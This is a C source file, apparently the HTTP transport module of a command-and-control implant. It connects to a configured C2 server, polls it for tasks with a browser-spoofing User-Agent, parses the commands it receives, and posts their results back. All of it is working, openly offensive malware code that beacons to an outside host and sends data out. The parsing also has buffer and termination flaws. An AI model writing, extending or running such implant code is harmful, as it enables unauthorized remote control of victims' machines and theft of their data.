#include "config.h"
#include "transport.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
//LinuxAPI
#include <unistd.h>
//network
#include <sys/socket.h> //socket
#include <netinet/in.h> //sockaddr_in
#include <arpa/inet.h> //inet_pton

static int current_sockfd = -1; //SOCKET

//if return 0 - success
int http_init(void) {
    current_sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if(current_sockfd == -1) {
        return 1;
    }  
    
    struct sockaddr_in addr_server;
    memset(&addr_server, 0, sizeof(addr_server));
    addr_server.sin_family = AF_INET;
    addr_server.sin_port = htons(SERVER_PORT);
    inet_pton(AF_INET, SERVER_IP, &addr_server.sin_addr);

    if(connect(current_sockfd, (struct sockaddr*)&addr_server, sizeof(addr_server)) == -1) {
        close(current_sockfd);
        return 1;
    }

    printf("[+/HTTP] Initialization success. Connect to c2.\n");
    fflush(stdout);
    sleep(1);

    return 0;
}

/**
 * @brief Функция парсинга поля http Content-Length в двух регистрах
 *
 * @param buf Заголовок http
 *
 * @return В положительном случае - значение поля Content-Length 
 *
*/
int parse_content_length(char* buf) {
    char* pos = strstr(buf, "Content-Length:");
    if(pos == NULL) {
        pos = strstr(buf, "content-length:");
    }
    if(pos == NULL) {
        return -1;
    }

    pos += strlen("Content-Length:"); //пропускаем символы

    while(*pos == ' ') {
        pos++; //пропуск пробелов
    }

    return atoi(pos);
}

//if return 0 - success
//command, task_id - выходные аргументы
static int http_get_command(char* command, char* task_id, size_t max_len_command, size_t max_len_task_id, char* agent_id) {
    char buf[2048] = {0};
    int request_len = snprintf(buf, 
            sizeof(buf),
            "GET /get_task/%s HTTP/1.1\r\n"
            "Host: %s:%d\r\n"
            "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36\r\n"
            "Connection: close\r\n\r\n",
            agent_id, SERVER_IP, SERVER_PORT);

    if(send(current_sockfd, buf, request_len, 0) == -1) {
        return 1;
    }

    //read answer
    int count_read = 0;
    int total = 0;
    char* headers_end = NULL;
    char* body = NULL;
    int content_length = -1;

    memset(buf, 0, sizeof(buf));
    while(total < sizeof(buf) - 1) {
        count_read = read(current_sockfd, buf + total, sizeof(buf) - 1 - total);
        if(count_read <= 0) {
            break;
        }
        total += count_read;

        if(headers_end == NULL) {
            headers_end = strstr(buf, "\r\n\r\n");
            if(headers_end != NULL) {
                content_length = parse_content_length(buf);
                if(content_length == -1) {
                    printf("[-/HTTP] Error, content-length.\n");
                    return 1;
                }
                body = headers_end + 4; //начало тела ответа           
            }
        }
        if(headers_end != NULL) {
            int read_body = total - (body - buf);
            if(read_body >= content_length) {
                break; //тело получено
            }
        }
    }
    buf[total] = '\0';

    if(body == NULL) {
        printf("[-/HTTP] Error, body answer is empty.\n");
        return 1;
    }

    char* quote = strchr(body, '\"');
    if(quote == NULL) {
        printf("[-/HTTP] Error, not found quote.\n");
        return 1;
    }
    body = quote + 1;

    if(strncmp(body, "task_id\"", 8) == 0) {
        body += 9;
        if(strncmp(body, "null", 4) == 0) {
            printf("[+/HTTP] No tasks for working.\n");
            fflush(stdout);
            sleep(1);
            return 1;
        }
        for(int i = 0; i < strlen(body) - 1; ++i) {
            if(body[i] == ',') {
                body[i] = '\0';
                break;
            }
        }
    } else {
        printf("[-/HTTP] Error parse task_id form json.\n");
        return 1;
    }

    if(strlen(body) >= max_len_command || strlen(task_id) >= max_len_command) {
        return 1;
    }
    strncpy(task_id, body, strlen(body));

    //parse answer for c2(command)
    body += (strlen(body) + 2);
    if(strncmp(body, "task\"", 5) == 0) {
        body += 7; 
        for(int i = strlen(body) - 1; i >= 0; --i) {
            if(body[i] == '\"') {
                body[i] = '\0';
                break;
            }
        }
    } else {
        printf("[-/HTTP] Error parse task form json.\n");
    }

    strncpy(command, body, strlen(body));

    printf("[+/HTTP] Command fetch from c2 success.\n");
    fflush(stdout);
    sleep(1);

    return 0;
}

void escape_json(char* dst, const char* src, size_t dst_size) {
    size_t i = 0, j = 0;
    for(; src[i] != '\0' && j < dst_size - 1; ++i) {
        switch(src[i]) {
            case '\n': dst[j++] = '\\'; dst[j++] = 'n'; break;
            case '\t': dst[j++] = '\\'; dst[j++] = 't'; break;
            case '\"': dst[j++] = '\\'; dst[j++] = '"'; break;
            case '\\': dst[j++] = '\\'; dst[j++] = '\\'; break;
            default: dst[j++] = src[i]; break;
        }
    }
    dst[j] = '\0';
}

//if return 0 - success
static int http_send_result(char* task_id, char* result) {
    if(result[strlen(result) - 1] == '\n') {
        result[strlen(result) - 1] = '\0';
    }
    
    //экранирование
    char escape_result[4096] = {0};
    escape_json(escape_result, result, 4096);

    char body[5000] = {0};
    snprintf(body,
            sizeof(body),
            "{\"task_id\":%s,\"result\":\"%s\"}",
            task_id,
            escape_result);
    int body_len = strlen(body);

    char request[6000] = {0};
    int answer_len = snprintf(request, sizeof(request),
            "POST /send_result HTTP/1.1\r\n"
            "Host: %s:%d\r\n"
            "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36\r\n"
            "Connection: close\r\n"
            "Content-Type: application/json\r\n"
            "Content-Length: %d\r\n\r\n"
            "%s",
            SERVER_IP, SERVER_PORT, body_len, body);
   
    if(send(current_sockfd, request, answer_len, 0) == -1) {
        return 1;
    }

    printf("[+/HTTP] Send result to c2 success.\n");

    return 0;
}

void http_cleanup(void) {
    close(current_sockfd);
}

//export module
TransportModule http_transport = {
    .name = "HTTP",
    .init = http_init,
    .get_command = http_get_command,
    .send_result = http_send_result,
    .cleanup = http_cleanup
};
